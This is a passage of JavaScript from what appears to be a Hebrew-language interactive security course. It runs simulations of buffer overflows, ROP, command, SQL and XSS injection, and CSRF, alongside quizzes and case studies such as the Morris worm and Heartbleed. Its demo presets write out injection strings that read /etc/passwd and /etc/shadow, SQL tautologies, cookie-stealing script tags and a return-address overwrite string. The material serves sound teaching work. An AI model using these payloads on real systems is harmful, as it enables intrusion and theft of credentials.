
const simTimers = {};
const simStepCounters = {};
function stopAllSimTimers() {
Object.keys(simTimers).forEach(k => {
if (simTimers[k]) {
clearInterval(simTimers[k]);
simTimers[k] = null;
}
const btn = document.getElementById('auto-btn-' + k);
if (btn) btn.textContent = '▶ הרצה אוטומטית';
});
}
function simUniversalStep(wrapperId) {
const idx = (simStepCounters[wrapperId] || 0) + 1;
simStepCounters[wrapperId] = idx;
if (wrapperId === 'sim-wrapper-6-1a') {
const modes = ['benign', 'canary_smash', 'ret_hijack'];
sim61_loadPayload(modes[idx % modes.length]);
sim61_step();
} else if (wrapperId === 'sim-wrapper-6-1b') {
const m = ['nop', 'jmpcall', 'xor'];
mini11_select(m[idx % m.length]);
} else if (wrapperId === 'sim-wrapper-6-1c') {
mini12_step(idx % 2 === 0 ? 4 : 5);
} else if (wrapperId === 'sim-wrapper-6-2a') {
const off = [0, 2, 3];
mini21_jump(off[idx % off.length]);
} else if (wrapperId === 'sim-wrapper-6-2b') {
if (sim62_state.chain.length === 0) {
sim62_addGadget(1); sim62_addGadget(2); sim62_addGadget(3); sim62_addGadget(4);
} else if (sim62_state.execStep >= sim62_state.chain.length) {
sim62_reset();
} else {
sim62_stepRet();
}
} else if (wrapperId === 'sim-wrapper-6-2c') {
const m = ['dep', 'aslr', 'canary'];
mini22_mode(m[idx % m.length]);
} else if (wrapperId === 'sim-wrapper-6-3a') {
const m = ['valid', 'attack', 'defended'];
mini31_run(m[idx % m.length]);
} else if (wrapperId === 'sim-wrapper-6-3b') {
const p = ['doc.pdf', 'file; cat etc/shadow', 'file | cat etc/shadow', 'file \n id'];
sim63_setPayload(p[idx % p.length]);
sim63_execute();
} else if (wrapperId === 'sim-wrapper-6-3c') {
const m = ['semi', 'pipe', 'whitelist'];
mini32_test(m[idx % m.length]);
} else if (wrapperId === 'sim-wrapper-6-4a') {
const p = ['Alice', "'x' or '1'='1", "' OR 2>1 --"];
sim64_setParam(p[idx % p.length]);
} else if (wrapperId === 'sim-wrapper-6-4b') {
const m = ['2>1', 'a=a', 'test', '6=6'];
mini42_inject(m[idx % m.length]);
} else if (wrapperId === 'sim-wrapper-6-4c') {
const m = ['php_vuln', 'internal_src', 'safe_ctx'];
sim64c_mode(m[idx % m.length]);
} else if (wrapperId === 'sim-wrapper-6-5a') {
const p = ['Hello World!', '<scr' + 'ipt>steal(document.cookie)</scr' + 'ipt>'];
sim65_setVal(p[idx % p.length]);
sim65_sendPayload();
} else if (wrapperId === 'sim-wrapper-6-5b') {
const m = ['external', 'stored', 'reflected'];
mini51_mode(m[idx % m.length]);
} else if (wrapperId === 'sim-wrapper-6-5c') {
const m = ['ascii', 'unicode', 'canonical'];
mini52_test(m[idx % m.length]);
} else if (wrapperId === 'sim-wrapper-6-6a') {
const m = ['qa', 'pentest', 'atomic'];
mini61_run(m[idx % m.length]);
} else if (wrapperId === 'sim-wrapper-6-6b') {
const tabs = ['iis', 'mmorpg', 'fuzzer'];
const t = tabs[idx % tabs.length];
sim66_switchSubTab(t);
if (t === 'iis') sim66_testIis();
else if (t === 'mmorpg') sim66_startTransfer(idx % 2 === 1);
else sim66_runFuzzRound();
} else if (wrapperId === 'sim-wrapper-6-6c') {
const m = ['path_vuln', 'path_safe', 'term_out'];
mini62_show(m[idx % m.length]);
} else if (wrapperId === 'sim-wrapper-6-7a') {
mini71_round((idx % 2) + 1);
} else if (wrapperId === 'sim-wrapper-6-7b') {
mini71_round((idx % 2) + 3);
} else if (wrapperId === 'sim-wrapper-deep-mitm') {
const m = ['legit', 'tamper', 'dns'];
dmitm_run(m[idx % m.length]);
} else if (wrapperId === 'sim-wrapper-deep-dos') {
const m = ['dos', 'ddos', 'drdos', 'deadlock'];
ddos_setMode(m[idx % m.length]);
} else if (wrapperId === 'sim-wrapper-deep-rop') {
drop_executeChain();
} else if (wrapperId === 'sim-wrapper-deep-cmd') {
const p = ['8.8.8.8', '8.8.8.8 ; ls -la', '8.8.8.8 && cat /etc/passwd', '8.8.8.8 | whoami'];
dcmd_set(p[idx % p.length]);
} else if (wrapperId === 'sim-wrapper-deep-sqli') {
const p = [['BOB', 'secret123'], ["x' or '1'='1", ''], ["admin' -- ", ''], ["x' or 'test'='te'+'st", '']];
const cur = p[idx % p.length];
dsqli_load(cur[0], cur[1]);
} else if (wrapperId === 'sim-wrapper-deep-xss') {
const p = [
"<scr" + "ipt>stealCookie('Stolen Cookie: SID=9981_AUTH')</scr" + "ipt>",
'<img src=x onerror="stealCookie(\'XSS via Image onerror!\')">',
"\\u003cscript\\u003estealCookie('UNICODE Equivalent XSS!')\\u003c/script\\u003e"
];
dxss_post(p[idx % p.length]);
} else if (wrapperId === 'sim-wrapper-deep-csrf') {
dcsrf_step((idx % 3) + 1);
} else if (wrapperId === 'sim-wrapper-case-bof') {
cbof_select((idx % 3) + 1);
} else if (wrapperId === 'sim-wrapper-6-7c') {
const tabs = ['peb', 'exc', 'heap'];
const t = tabs[idx % tabs.length];
sim67_switchSub(t);
if (t === 'peb') sim67_runPebCheck();
else if (t === 'exc') sim67_testException(true);
else { sim67_sprayHeap(); sim67_blindJump(); }
}
}
function simUniversalToggleAuto(wrapperId) {
const btn = document.getElementById('auto-btn-' + wrapperId);
if (simTimers[wrapperId]) {
clearInterval(simTimers[wrapperId]);
simTimers[wrapperId] = null;
if (btn) btn.textContent = '▶ הרצה אוטומטית';
} else {
stopAllSimTimers();
if (btn) btn.textContent = '⏸ השהה אוטומטית';
simTimers[wrapperId] = setInterval(() => simUniversalStep(wrapperId), 2100);
}
}
function simUniversalReset(wrapperId) {
stopAllSimTimers();
simStepCounters[wrapperId] = 0;
const simNum = wrapperId.replace('sim-wrapper-', '');
if (simNum === '6-1a') sim61_reset();
else if (simNum === '6-1b') mini11_select('nop');
else if (simNum === '6-1c') mini12_step(4);
else if (simNum === '6-2a') mini21_jump(0);
else if (simNum === '6-2b') sim62_reset();
else if (simNum === '6-2c') mini22_mode('dep');
else if (simNum === '6-3a') mini31_run('valid');
else if (simNum === '6-3b') sim63_reset();
else if (simNum === '6-3c') mini32_test('semi');
else if (simNum === '6-4a') sim64_reset();
else if (simNum === '6-4b') mini42_inject('2>1');
else if (simNum === '6-4c') sim64c_mode('php_vuln');
else if (simNum === '6-5a') sim65_reset();
else if (simNum === '6-5b') mini51_mode('external');
else if (simNum === '6-5c') mini52_test('ascii');
else if (simNum === '6-6a') mini61_run('qa');
else if (simNum === '6-6b') sim66_switchSubTab('iis');
else if (simNum === '6-6c') mini62_show('path_vuln');
else if (simNum === '6-7a') mini71_round(1);
else if (simNum === '6-7b') mini71_round(3);
else if (simNum === '6-7c') { sim67_switchSub('peb'); sim67_init(); }
else if (simNum === 'deep-mitm') dmitm_run('legit');
else if (simNum === 'deep-dos') ddos_setMode('dos');
else if (simNum === 'deep-rop') drop_loadPreset('correct');
else if (simNum === 'deep-cmd') { document.getElementById('dcmd-safe-toggle').checked = false; dcmd_set('8.8.8.8'); }
else if (simNum === 'deep-sqli') { document.getElementById('dsqli-prep-toggle').checked = false; dsqli_load('BOB', 'secret123'); }
else if (simNum === 'deep-xss') { document.getElementById('dxss-sanitize').checked = false; dxss_post("<scr" + "ipt>stealCookie('Stolen Cookie: SID=9981_AUTH')</scr" + "ipt>"); }
else if (simNum === 'deep-csrf') dcsrf_step(1);
else if (simNum === 'case-bof') cbof_select(1);
}
function mini31_run(mode) {
const s1 = document.getElementById('mini31-step1');
const s2 = document.getElementById('mini31-step2');
const s3 = document.getElementById('mini31-step3');
if (!s1 || !s2 || !s3) return;
if (mode === 'benign') {
s1.innerHTML = '1. קלט המשתמש: <code>"report_2026.txt"</code> (אורך: 15 תווים, טקסט תקני).';
s2.innerHTML = '2. פונקציית השירות <code>ValidateInputAsFileName</code>: ✅ מאשרת – אורך תקין, ללא תווים מיוחדים או רווחים.';
s3.innerHTML = '3. ביצוע בטוח: הפקודה <code>ls report_2026.txt &gt; output</code> מורצת בבטחה ומחזירה את פרטי הקובץ.';
} else if (mode === 'internal') {
s1.innerHTML = '1. קלט ממקור פנימי ("בטוח לכאורה"): מחרוזת מאפליקציית שירות פנימית עם תו מפריד <code>data.csv; id</code>.';
s2.innerHTML = '2. ללא בדיקה (בהנחה שגויה שהמקור הפנימי בטוח): ⚠️ החוליה החלשה בשרשרת מאפשרת הזרקת פקודה פנימית!';
s3.innerHTML = '3. לקח הנדסי: כתיבת קוד בטוח היא הכרח גם באפליקציות פנימיות – לעולם לא סומכים על קלט ללא אימות מבנה והקשר!';
} else {
s1.innerHTML = '1. קלט תוקף: <code>"file; cat etc\\shadow"</code> (מכיל רווחים, נקודה-פסיק ולוכסן).';
s2.innerHTML = '2. פונקציית השירות <code>ValidateInputAsFileName</code>: 🛡️ חוסמת מיד! מזהה תווים מיוחדים ורווחים שאינם חוקיים בשם קובץ.';
s3.innerHTML = '3. מניעה מלאה: הקריאה ל-<code>syscall</code> אינה מתבצעת כלל והמערכת מוגנת.';
}
}
function mini52_test(m) {
if (typeof mini52_mode === 'function') mini52_mode(m);
}
function mini62_show(m) {
const v = document.getElementById('mini62-view');
if (!v) return;
if (m === 'path_vuln') {
v.innerHTML = '<strong class="text-rose-900 block mb-1">❌ תקיפת משתנה הסביבה PATH (זיהום PATH):</strong><p>התוכנית קוראת ל-<code>system("grep pattern file")</code> ללא נתיב מלא. התוקף שותל תוכנית זדונית בשם <code>grep</code> בספרייה <code>/tmp/evil</code> ומשנה את משתנה הסביבה ל-<code>PATH=/tmp/evil:$PATH</code>. מערכת ההפעלה מריצה את ה-<code>grep</code> הזדוני של התוקף!</p>';
} else if (m === 'path_safe') {
v.innerHTML = '<strong class="text-emerald-900 block mb-1">✅ הגנה: נתיב מוחלט (Absolute Path) וסביבה מבוקרת:</strong><p>המתכנת מפעיל את התוכנית במיקומה המדויק והקבוע <code>/bin/grep</code> ומאפס את משתנה ה-<code>PATH</code> לספריות מערכת מוגנות בלבד.</p>';
} else {
v.innerHTML = '<strong class="text-amber-900 block mb-1">⚠️ סכנת פלט מתפרש בטרמינל (Terminal Escape Injection):</strong><p>התוכנית מדפיסה פלט שמכיל רצפי בקרה זדוניים (Escape Sequences). התוכנית עצמה מסתיימת ללא נזק, אך הטרמינל של המשתמש מפרש את הפלט כפקודות ומריץ אותן במחשב המשתמש לאחר סיום התוכנית! הפתרון: סינון וקנוניקליזציה גם לפלט.</p>';
}
}
function mini71_round(r) {
if (typeof mini71_step === 'function') mini71_step(r);
}
/* ==========================================================================
NAVIGATION, MODALS & GLOBAL UI CONTROLLERS
========================================================================== */
const TABS = ['tab-bof', 'tab-rop', 'tab-cmd', 'tab-sqli', 'tab-xss', 'tab-secure-code', 'tab-anti-debug'];
let currentActiveTab = 'tab-bof';
let activeSimWrapper = null;
let currentModalTab = 'open'; // 'open' or 'mcq'
let activeQuestionsTarget = null;
function showTab(tabId) {
if (!tabId) return;
currentActiveTab = tabId;
// Hide all tabs & reset sidebar button styles
document.querySelectorAll('.tab-content').forEach(el => {
el.classList.remove('active');
el.style.display = 'none';
});
document.querySelectorAll('.nav-btn').forEach(btn => {
btn.classList.remove('active-nav', 'active', 'bg-emerald-100/90', 'text-emerald-950', 'border-emerald-300', 'font-black');
btn.classList.add('text-stone-700');
});
// Show target tab
const targetEl = document.getElementById(tabId);
const targetBtn = document.getElementById('btn-' + tabId);
if (targetEl) {
targetEl.style.display = 'block';
setTimeout(() => targetEl.classList.add('active'), 10);
}
if (targetBtn) {
targetBtn.classList.add('active-nav', 'active');
targetBtn.classList.remove('text-stone-700');
}
// Auto-collapse sidebar drawer on mobile after selecting a unit
if (window.innerWidth < 768) {
document.body.classList.add('sidebar-collapsed');
}
// Scroll main-content container and window to top
const mainContent = document.getElementById('main-content');
if (mainContent) mainContent.scrollTop = 0;
window.scrollTo({ top: 0, behavior: 'smooth' });
// Store in localStorage
try { localStorage.setItem('ch6_active_tab', tabId); } catch(e) {}
// KaTeX / Math rendering
if (window.renderMathInElement && targetEl) {
try { renderMathInElement(targetEl); } catch(e) {}
}
}
function showQuestions(tabId, title, evt) {
if (evt) evt.stopPropagation();
activeQuestionsTarget = tabId;
const modal = document.getElementById('questions-modal');
const modalTitle = document.getElementById('questions-modal-title');
const mountPoint = document.getElementById('questions-mount-point');
if (!modal || !mountPoint) return;
if (modalTitle) modalTitle.textContent = title || 'מאגר שאלות לתרגול מעמיק';
// Fetch questions from repository
let unitKey = tabId;
if (!unitKey.startsWith('tab-')) {
unitKey = 'tab-' + unitKey;
}
if (window.innerWidth < 768) {
document.body.classList.add('sidebar-collapsed');
}
const repoUnit = document.getElementById('questions-' + unitKey);
if (repoUnit) {
mountPoint.innerHTML = repoUnit.innerHTML;
const oCnt = mountPoint.querySelectorAll('.open-questions-list > details').length;
const mCnt = mountPoint.querySelectorAll('.mcq-questions-list > .q-item-box').length;
const openBtn = document.getElementById('modal-tab-open-btn');
const mcqBtn = document.getElementById('modal-tab-mcq-btn');
if (openBtn) openBtn.innerHTML = '<span>📝</span><span>שאלות פתוחות והעמקה (' + oCnt + ')</span>';
if (mcqBtn) mcqBtn.innerHTML = '<span>🎯</span><span>שאלות אמריקאיות (' + mCnt + ')</span>';
switchModalTab('open');
}
modal.classList.remove('hidden', 'opacity-0', 'pointer-events-none');
modal.style.display = 'flex';
const inner = modal.querySelector('.transform');
if (inner) { inner.classList.remove('scale-95'); inner.classList.add('scale-100'); }
if (window.renderMathInElement) {
try { renderMathInElement(modal); } catch(e) {}
}
}
function closeQuestionsModal() {
const modal = document.getElementById('questions-modal');
if (modal) {
modal.classList.add('hidden', 'opacity-0', 'pointer-events-none');
modal.style.display = 'none';
}
}
function switchModalTab(type) {
currentModalTab = type;
const openBtn = document.getElementById('modal-tab-open-btn');
const mcqBtn = document.getElementById('modal-tab-mcq-btn');
const mountPoint = document.getElementById('questions-mount-point');
if (!mountPoint) return;
const openList = mountPoint.querySelector('.open-questions-list');
const mcqList = mountPoint.querySelector('.mcq-questions-list');
if (type === 'open') {
if (openList) { openList.classList.remove('hidden'); openList.style.display = 'block'; }
if (mcqList) { mcqList.classList.add('hidden'); mcqList.style.display = 'none'; }
if (openBtn) {
openBtn.className = "px-4 py-2 rounded-xl bg-emerald-600 text-white text-xs md:text-sm font-bold shadow-sm transition-all flex items-center gap-1.5 cursor-pointer";
}
if (mcqBtn) {
mcqBtn.className = "px-4 py-2 rounded-xl bg-slate-100 hover:bg-slate-200 text-slate-700 text-xs md:text-sm font-bold transition-all flex items-center gap-1.5 cursor-pointer";
}
} else {
if (openList) { openList.classList.add('hidden'); openList.style.display = 'none'; }
if (mcqList) { mcqList.classList.remove('hidden'); mcqList.style.display = 'block'; }
if (openBtn) {
openBtn.className = "px-4 py-2 rounded-xl bg-slate-100 hover:bg-slate-200 text-slate-700 text-xs md:text-sm font-bold transition-all flex items-center gap-1.5 cursor-pointer";
}
if (mcqBtn) {
mcqBtn.className = "px-4 py-2 rounded-xl bg-emerald-600 text-white text-xs md:text-sm font-bold shadow-sm transition-all flex items-center gap-1.5 cursor-pointer";
}
}
}
function handleOptionClick(btn, isCorrect, explanation) {
const box = btn.closest('.q-item-box');
if (!box) return;
if (box.getAttribute('data-answered') === 'true') return;
box.setAttribute('data-answered', 'true');
const btns = box.querySelectorAll('.q-option-btn');
btns.forEach(b => {
b.classList.add('pointer-events-none', 'opacity-80');
});
const feedbackBox = box.querySelector('.q-feedback-box');
if (isCorrect) {
btn.classList.add('bg-emerald-600', 'text-white', 'border-emerald-700');
const badge = btn.querySelector('span:first-child');
if (badge) badge.className = "w-6 h-6 rounded-full bg-emerald-700 text-white flex items-center justify-center text-xs font-bold shrink-0";
if (feedbackBox) {
feedbackBox.className = "q-feedback-box mt-3 p-3.5 rounded-xl text-xs font-medium bg-emerald-50 text-emerald-950 border border-emerald-300 leading-relaxed block";
feedbackBox.innerHTML = `<strong>✅ תשובה נכונה!</strong> ${explanation}`;
}
} else {
btn.classList.add('bg-rose-600', 'text-white', 'border-rose-700');
const badge = btn.querySelector('span:first-child');
if (badge) badge.className = "w-6 h-6 rounded-full bg-rose-700 text-white flex items-center justify-center text-xs font-bold shrink-0";
if (feedbackBox) {
feedbackBox.className = "q-feedback-box mt-3 p-3.5 rounded-xl text-xs font-medium bg-rose-50 text-rose-950 border border-rose-300 leading-relaxed block";
feedbackBox.innerHTML = `<strong>❌ תשובה שגויה.</strong> ${explanation}`;
}
}
}

let cbof_curr = 1;
function cbof_select(idx) {
    cbof_curr = idx;
    [1, 2, 3].forEach(i => {
        const b = document.getElementById('cbof-btn-' + i);
        if (!b) return;
        if (i === idx) {
            b.className = "p-3 rounded-2xl font-bold border-2 transition cursor-pointer bg-emerald-600 text-white border-emerald-700 text-right shadow-xs";
        } else {
            b.className = "p-3 rounded-2xl font-bold border-2 transition cursor-pointer bg-white text-slate-800 border-emerald-200 hover:bg-emerald-50 text-right";
        }
    });
    const v = document.getElementById('cbof-view');
    if (!v) return;
    if (idx === 1) {
        v.innerHTML = `<div class="space-y-2">
            <h4 class="font-black text-emerald-950 text-base">🐛 תולעת מוריס (Morris Worm, נובמבר 1988) ותולעת Slammer (ינואר 2003)</h4>
            <p>• <strong>תולעת מוריס (התולעת הראשונה באינטרנט):</strong> נכתבה ע"י רוברט מוריס (דוקטורנט בקורנל) והדביקה כ-6,000 מחשבי UNIX (עשירית מהאינטרנט דאז) תוך יממה. התולעת ניצלה 4 וקטורי תקיפה ובראשם <strong>פגיעות Buffer Overflow בשירות <code>fingerd</code></strong> (קריאת קלט ב-<code>gets</code> ללא בדיקת אורך), לצד באג ב-<code>sendmail</code>, קובצי <code>/etc/.rhosts</code> וניחוש סיסמאות. כדי למנוע תשובות "כן" מזויפות, מוריס תכנת אותה לשכפל את עצמה בכל פעם שביעית שבה מחשב ענה שהוא כבר נגוע – מה שגרם להצפה ולקריסת הרשת, והוביל להקמת ארגון <strong>CERT</strong> ע"י DARPA.</p>
            <p>• <strong>תולעת Code Red (2001) מול תולעת Slammer (2003):</strong> תולעת <code>Code Red</code> ניצלה גלישת חוצץ בשרת ה-IIS של מיקרוסופט והכפילה את עצמה כל 37 דקות (359,000 מחשבים ב-14 שעות) באמצעות סריקה ב-<strong>TCP</strong> (שחייבה המתנה ל-3-Way Handshake). לעומתה, תולעת <strong>Slammer</strong> (2003) ניצלה פגיעות Buffer Overflow ב-Microsoft SQL Server וארזה את כל הקוד שלה בתוך <strong>חבילת UDP בודדת</strong> (ללא המתנה לחיצת יד!) – וכך הפכה לתולעת המהירה בהיסטוריה שהכפילה את עצמה כל <strong>8.5 שניות</strong> והדביקה 90% מהשרתים הפגיעים תוך 10 דקות בלבד!</p>
        </div>`;
    } else if (idx === 2) {
        v.innerHTML = `<div class="space-y-2">
            <h4 class="font-black text-emerald-950 text-base">🛡️ מימוש הגנות Buffer Overrun ב-Windows (דגל הקומפיילר /GS ומדיניות אתחול שירותים)</h4>
            <p>• <strong>תהליך SDL ודגל הקומפיילר <code>/GS</code> (Stack-Based Buffer Overrun Detection):</strong> החל מ-Windows Vista מיקרוסופט הפעילה כברירת מחדל את דגל הקומפיילר <code>/GS</code> המוסיף קנרית (Security Cookie) למסגרת המחסנית. כדי לחסוך בתקורת ביצועים, הקנרית מתווספת לפונקציות שיש להן לפחות 4 בתים של נתונים רציפים במחסנית ושמקבלות מצביע או חוצץ כארגומנט.</p>
            <p>• <strong>שילוב שכבות ההגנה ב-Windows:</strong> (1) סימון דפי זיכרון כלא-ניתנים להרצה באמצעות <strong>DEP / NX / XD</strong> (קישור עם דגל <code>/NXCOMPAT</code>); (2) <strong>Stack &amp; Heap Randomization</strong> ו-<strong>Image Randomization (ASLR)</strong> שבה מערכת ההפעלה עולה באחת מ-256 תצורות זיכרון אקראיות; (3) <strong>Service Restart Policy (מדיניות אתחול שירותים):</strong> שירות שנופל מאותחל אוטומטית לטובת אמינות, אך הדבר מסייע לתוקפים לבצע ניסיונות Brute Force חוזרים מול ASLR! לכן שירותים קריטיים מוגבלים לאתחול אוטומטי פעמיים בלבד (נותן לתוקף רק 2 ניסיונות לפני שנדרש אתחול ידני).</p>
        </div>`;
    } else {
        v.innerHTML = `<div class="space-y-2">
            <h4 class="font-black text-emerald-950 text-base">💔 חולשת Heartbleed (OpenSSL, 2014): קריאה מחוץ לגבולות (Buffer Over-read)</h4>
            <p>• <strong>המנגנון הטכני:</strong> בהרחבת ה-Heartbeat של פרוטוקול TLS, הלקוח שולח לשרת מחרוזת קצרה ומציין בשדה מספרי את אורכה, והשרת מעתיק אותה בחזרה. בגרסה הפגיעה של OpenSSL, השרת לא בדק שהאורך המוצהר קטן או שווה לאורך המערך בפועל (כמו הפרת התנאי <code>n &lt;= size(src)</code> בפונקציה <code>copy_at</code>!).</p>
            <p>• <strong>התוצאה (פגיעה בסודיות ללא קריסה):</strong> תוקף שלח מחרוזת בת בית אחד אך הצהיר שאורכה 65,535 בתים. השרת לא ביצע גלישת כתיבה (Buffer Overflow) כי הקצה חוצץ יעד גדול מספיק, אלא ביצע <strong>קריאה מחוץ לגבולות (Buffer Over-read)</strong> והעתיק לתשובה עד 64KB של מידע גולמי מתוך זיכרון ה-Heap הסמוך – כולל מפתחות הצפנה פרטיים, סיסמאות משתמשים ועוגיות סשן!</p>
        </div>`;
    }
}

function openSingleSim(simIdOrWrapper, titleText) {
stopAllSimTimers();
const modal = document.getElementById('single-sim-modal');
const titleEl = document.getElementById('single-sim-title');
const mountPoint = document.getElementById('single-sim-mount-point');
const store = document.getElementById('simulations-store');
if (!modal || !mountPoint || !store) return;
if (activeSimWrapper) {
activeSimWrapper.classList.add('hidden');
store.appendChild(activeSimWrapper);
activeSimWrapper = null;
}
let wrapperId = simIdOrWrapper;
if (!wrapperId.startsWith('sim-wrapper-')) {
wrapperId = 'sim-wrapper-' + wrapperId.replace('sim-', '');
}
const targetWrapper = document.getElementById(wrapperId);
if (!targetWrapper) {
console.error("Simulation wrapper not found:", wrapperId);
return;
}
if (titleEl) {
titleEl.innerHTML = `<span>🕹️</span> <span>${titleText || 'מעבדת סימולציה אינטראקטיבית'}</span>`;
}
mountPoint.innerHTML = '';
mountPoint.appendChild(targetWrapper);
targetWrapper.style.display = 'block';
targetWrapper.classList.remove('hidden');
activeSimWrapper = targetWrapper;
modal.classList.remove('hidden', 'opacity-0', 'pointer-events-none');
modal.style.display = 'flex';
const inner = modal.querySelector('.transform');
if (inner) { inner.classList.remove('scale-95'); inner.classList.add('scale-100'); }
window.dispatchEvent(new Event('resize'));
const simNum = wrapperId.replace('sim-wrapper-', '');
if (simNum === '6-1a') sim61_init();
else if (simNum === '6-1b') mini11_select('nop');
else if (simNum === '6-1c') mini12_step(5);
else if (simNum === '6-2a') mini21_jump(2);
else if (simNum === '6-2b') sim62_init();
else if (simNum === '6-2c') mini22_mode('aslr');
else if (simNum === '6-3a') mini31_run('defended');
else if (simNum === '6-3b') sim63_init();
else if (simNum === '6-3c') mini32_test('pipe');
else if (simNum === '6-4a') sim64_init();
else if (simNum === '6-4b') mini42_inject('2>1');
else if (simNum === '6-4c') sim64c_mode('php_vuln');
else if (simNum === '6-5a') sim65_init();
else if (simNum === '6-5b') mini51_mode('stored');
else if (simNum === '6-5c') mini52_test('unicode');
else if (simNum === '6-6a') mini61_run('pentest');
else if (simNum === '6-6b') sim66_init();
else if (simNum === '6-6c') mini62_show('path_vuln');
else if (simNum === '6-7a') mini71_round(1);
else if (simNum === '6-7b') mini71_round(3);
else if (simNum === '6-7c') sim67_init();
else if (simNum === 'deep-mitm') dmitm_run('tamper');
else if (simNum === 'deep-dos') ddos_setMode('ddos');
else if (simNum === 'deep-rop') drop_loadPreset('correct');
else if (simNum === 'deep-cmd') dcmd_set('8.8.8.8 ; ls -la');
else if (simNum === 'deep-sqli') dsqli_load("x' or '1'='1", '');
else if (simNum === 'deep-xss') dxss_post("<scr" + "ipt>stealCookie('Stolen Cookie: SID=9981_AUTH')</scr" + "ipt>");
else if (simNum === 'deep-csrf') dcsrf_step(3);
else if (simNum === 'case-bof') cbof_select(1);
}
function closeSingleSim() {
stopAllSimTimers();
const modal = document.getElementById('single-sim-modal');
const store = document.getElementById('simulations-store');
if (!modal) return;
const inner = modal.querySelector('.transform');
if (inner) { inner.classList.remove('scale-100'); inner.classList.add('scale-95'); }
modal.classList.add('hidden', 'opacity-0', 'pointer-events-none');
modal.style.display = 'none';
if (activeSimWrapper && store) {
activeSimWrapper.classList.add('hidden');
store.appendChild(activeSimWrapper);
activeSimWrapper = null;
}
}
function toggleSidebar() {
document.body.classList.toggle('sidebar-collapsed');
const isCollapsed = document.body.classList.contains('sidebar-collapsed');
try {
localStorage.setItem('ch6_sidebar_collapsed', isCollapsed ? 'true' : 'false');
} catch(e) {}
}
// Theme handled via theme-manager.js; study mode handled via setStudyMode()
function toggleStudyMode() {
setStudyMode(currentStudyMode === 'deep' ? 'fast' : 'deep');
}
/* ==========================================================================
SIMULATION 6.1: STACK BUFFER OVERFLOW ENGINE
========================================================================== */
let sim61_state = {
input: "Alice",
canaryActive: true,
depActive: true,
aslrActive: false
};
function sim61_init() {
sim61_renderBufCells();
sim61_onInputChange();
}
function sim61_reset() {
sim61_state.input = "Alice";
const inputEl = document.getElementById('sim61-input-text');
if (inputEl) inputEl.value = "Alice";
sim61_updateDefenses();
sim61_onInputChange();
const statusBox = document.getElementById('sim61-status-box');
if (statusBox) {
statusBox.className = "mt-4 p-4 rounded-xl bg-slate-950 border border-slate-800 text-xs space-y-1.5 font-mono";
document.getElementById('sim61-status-title').textContent = "ממתין להרצה (Ready)";
document.getElementById('sim61-status-title').className = "text-emerald-400";
document.getElementById('sim61-status-desc').textContent = "החוצץ אותחל. כתובת החזרה מצביעה לפונקציית main בכתובת 0x0804843b.";
}
}
function sim61_loadPayload(type) {
const inputEl = document.getElementById('sim61-input-text');
if (type === 'benign') sim61_state.input = "Alice";
if (type === 'canary_smash') sim61_state.input = "AAAAAAAAAAAA"; // 12 bytes: fills 8 buf + 4 canary
if (type === 'ret_hijack') sim61_state.input = "AAAAAAAAAAAA\xef\xbe\xad\xde\x3b\x84\x04\x08"; // 20 bytes: smash ret
if (inputEl) inputEl.value = sim61_state.input;
sim61_onInputChange();
}
function sim61_onInputChange() {
const inputEl = document.getElementById('sim61-input-text');
if (inputEl) sim61_state.input = inputEl.value;
const lenEl = document.getElementById('sim61-input-len');
if (lenEl) lenEl.textContent = sim61_state.input.length;
sim61_renderBufCells();
}
function sim61_updateDefenses() {
sim61_state.canaryActive = document.getElementById('sim61-def-canary').checked;
sim61_state.depActive = document.getElementById('sim61-def-dep').checked;
sim61_state.aslrActive = document.getElementById('sim61-def-aslr').checked;
const canarySlot = document.getElementById('sim61-slot-canary');
if (canarySlot) {
if (!sim61_state.canaryActive) {
canarySlot.classList.add('opacity-40');
document.getElementById('sim61-badge-canary').textContent = "מבוטל ע\"י מהדר";
document.getElementById('sim61-badge-canary').className = "text-[10px] px-1.5 py-0.5 rounded bg-slate-800 text-slate-400";
} else {
canarySlot.classList.remove('opacity-40');
document.getElementById('sim61-badge-canary').textContent = "שלם ומוגן";
document.getElementById('sim61-badge-canary').className = "text-[10px] px-1.5 py-0.5 rounded bg-emerald-950 text-emerald-300";
}
}
}
function sim61_renderBufCells() {
const container = document.getElementById('sim61-buf-cells');
if (!container) return;
container.innerHTML = '';
const str = sim61_state.input;
for (let i = 0; i < 8; i++) {
const char = i < str.length ? str[i] : '\\0';
const hex = i < str.length ? '0x' + str.charCodeAt(i).toString(16).toUpperCase() : '0x00';
const isFilled = i < str.length;
const div = document.createElement('div');
div.className = `p-1.5 rounded-md border text-center transition-all ${
isFilled ? 'bg-emerald-950/80 border-emerald-500 text-emerald-300 font-bold' : 'bg-slate-900 border-slate-800 text-slate-500'
}`;
div.innerHTML = `<span class="block text-[11px] font-mono">${char}</span><span class="text-[9px] text-slate-400 block">${hex}</span>`;
container.appendChild(div);
}
// Check Canary Corruption
const canaryBadge = document.getElementById('sim61-badge-canary');
const canaryVal = document.getElementById('sim61-val-canary');
if (str.length > 8 && sim61_state.canaryActive) {
if (canaryBadge) {
canaryBadge.textContent = "⚠️ נדרס בזיכרון!";
canaryBadge.className = "text-[10px] px-1.5 py-0.5 rounded bg-rose-950 text-rose-300 font-bold animate-pulse";
}
if (canaryVal) {
canaryVal.textContent = "0x41414141";
canaryVal.className = "px-2 py-0.5 rounded bg-slate-900 text-rose-400 font-bold";
}
} else if (sim61_state.canaryActive) {
if (canaryBadge) {
canaryBadge.textContent = "שלם ומוגן";
canaryBadge.className = "text-[10px] px-1.5 py-0.5 rounded bg-emerald-950 text-emerald-300";
}
if (canaryVal) {
canaryVal.textContent = "0xDEADBEEF";
canaryVal.className = "px-2 py-0.5 rounded bg-slate-900 text-amber-300 font-bold";
}
}
// Check Return Address
const retBadge = document.getElementById('sim61-badge-ret');
const retVal = document.getElementById('sim61-val-ret');
if (str.length > 16) {
if (retBadge) {
retBadge.textContent = "💀 נדרס ע\"י תוקף!";
retBadge.className = "text-[10px] px-1.5 py-0.5 rounded bg-rose-950 text-rose-300 font-bold";
}
if (retVal) {
retVal.textContent = "0x0804BEEF";
retVal.className = "px-2 py-0.5 rounded bg-slate-900 text-rose-400 font-bold";
}
} else {
if (retBadge) {
retBadge.textContent = "תקין (main)";
retBadge.className = "text-[10px] px-1.5 py-0.5 rounded bg-emerald-950 text-emerald-300";
}
if (retVal) {
retVal.textContent = "0x0804843B";
retVal.className = "px-2 py-0.5 rounded bg-slate-900 text-emerald-400 font-bold";
}
}
}
function sim61_step() {
const len = sim61_state.input.length;
const statusBox = document.getElementById('sim61-status-box');
const titleEl = document.getElementById('sim61-status-title');
const descEl = document.getElementById('sim61-status-desc');
if (len <= 8) {
